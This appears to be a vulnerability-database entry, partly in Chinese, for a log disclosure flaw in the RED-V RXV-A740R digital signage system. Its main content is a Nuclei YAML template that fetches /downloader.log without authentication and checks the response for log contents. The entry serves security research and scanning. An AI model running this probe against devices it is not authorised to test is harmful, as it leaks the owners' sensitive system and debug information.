---
title: 'redv-super-logs: RED-V Super Digital Signage System RXV-A740R - Log Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: RED-V Super Digital Signage System RXV-A740R
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/redv-super-logs.yaml
biupoc_url: https://poc.biu.life/ti/nnoN0lmX8CCydmpI58OCUNWFVpTHG9Yz7-aeGF81vEgbP-cmxIwFI_epd7oSc08WtaCITgF3s-WAmbJ-5apNjofnrIn0WlslMnD3ExHGqINiLs1OdronBREK-Mne1MEdT89TVYHXnfgGgHhtxYP6
references:
- https://cxsecurity.com/issue/WLB-2020110130
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/redv-super-logs.yaml
- https://cve.imfht.com/detail/CVE-2020-36921?lang=en
- https://www.vulncheck.com/advisories/red-v-super-digital-signage-system-log-information-disclosure-vulnerability
- https://s4e.io/tools/red-v-super-digital-signage-system-rxv-a740r-exposure-scanner
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2020-5609.php
- https://www.cve.org/CVERecord?id=CVE-2020-36921
- https://www.redpacketsecurity.com/cve-alert-cve-2020-36921-red-red-v-super-digital-signage-system-rxv-a740r/
- https://red-v.tv/rxva740r.html
---

# redv-super-logs: RED-V Super Digital Signage System RXV-A740R - Log Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nnoN0lmX8CCydmpI58OCUNWFVpTHG9Yz7-aeGF81vEgbP-cmxIwFI_epd7oSc08WtaCITgF3s-WAmbJ-5apNjofnrIn0WlslMnD3ExHGqINiLs1OdronBREK-Mne1MEdT89TVYHXnfgGgHhtxYP6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：RED-V Super Digital Signage System RXV-A740R
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The application is vulnerable to sensitive information disclosure vulnerability. An unauthenticated attacker can visit several endpoints and disclose the webserver's log file list containing sensitive system resources and debug log information running on the device.

## PoC

```yaml
id: redv-super-logs

info:
  name: RED-V Super Digital Signage System RXV-A740R - Log Information Disclosure
  author: r3Y3r53
  severity: medium
  description: |
    The application is vulnerable to sensitive information disclosure vulnerability. An unauthenticated attacker can visit several endpoints and disclose the webserver's log file list containing sensitive system resources and debug log information running on the device.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5609.php
  metadata:
    verified: true
    max-request: 1
  tags: redv,log,disclosure,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/downloader.log"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/plain")'
          - 'contains_all(body, "Log file", "[LogParser]", "[INFO]")'
        condition: and
# digest: 4a0a0047304502200af195d2ad9de95400b4ad305318387300e3b97ee5234cabdf4f11d32753cfb5022100f26e980b2788a00a4b262b8b349a40addeba17b5d93adb502d0b8fbd6030faa0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_redv-super-logs-red-v-super-digital-signage-system-rxv-a740r-log-information-disclosure.yaml`](../../pocs/2025/2025_redv-super-logs-red-v-super-digital-signage-system-rxv-a740r-log-information-disclosure.yaml)


## 参考链接

- https://cxsecurity.com/issue/WLB-2020110130
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/redv-super-logs.yaml
- https://cve.imfht.com/detail/CVE-2020-36921?lang=en
- https://www.vulncheck.com/advisories/red-v-super-digital-signage-system-log-information-disclosure-vulnerability
- https://s4e.io/tools/red-v-super-digital-signage-system-rxv-a740r-exposure-scanner
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2020-5609.php
- https://www.cve.org/CVERecord?id=CVE-2020-36921
- https://www.redpacketsecurity.com/cve-alert-cve-2020-36921-red-red-v-super-digital-signage-system-rxv-a740r/
- https://red-v.tv/rxva740r.html
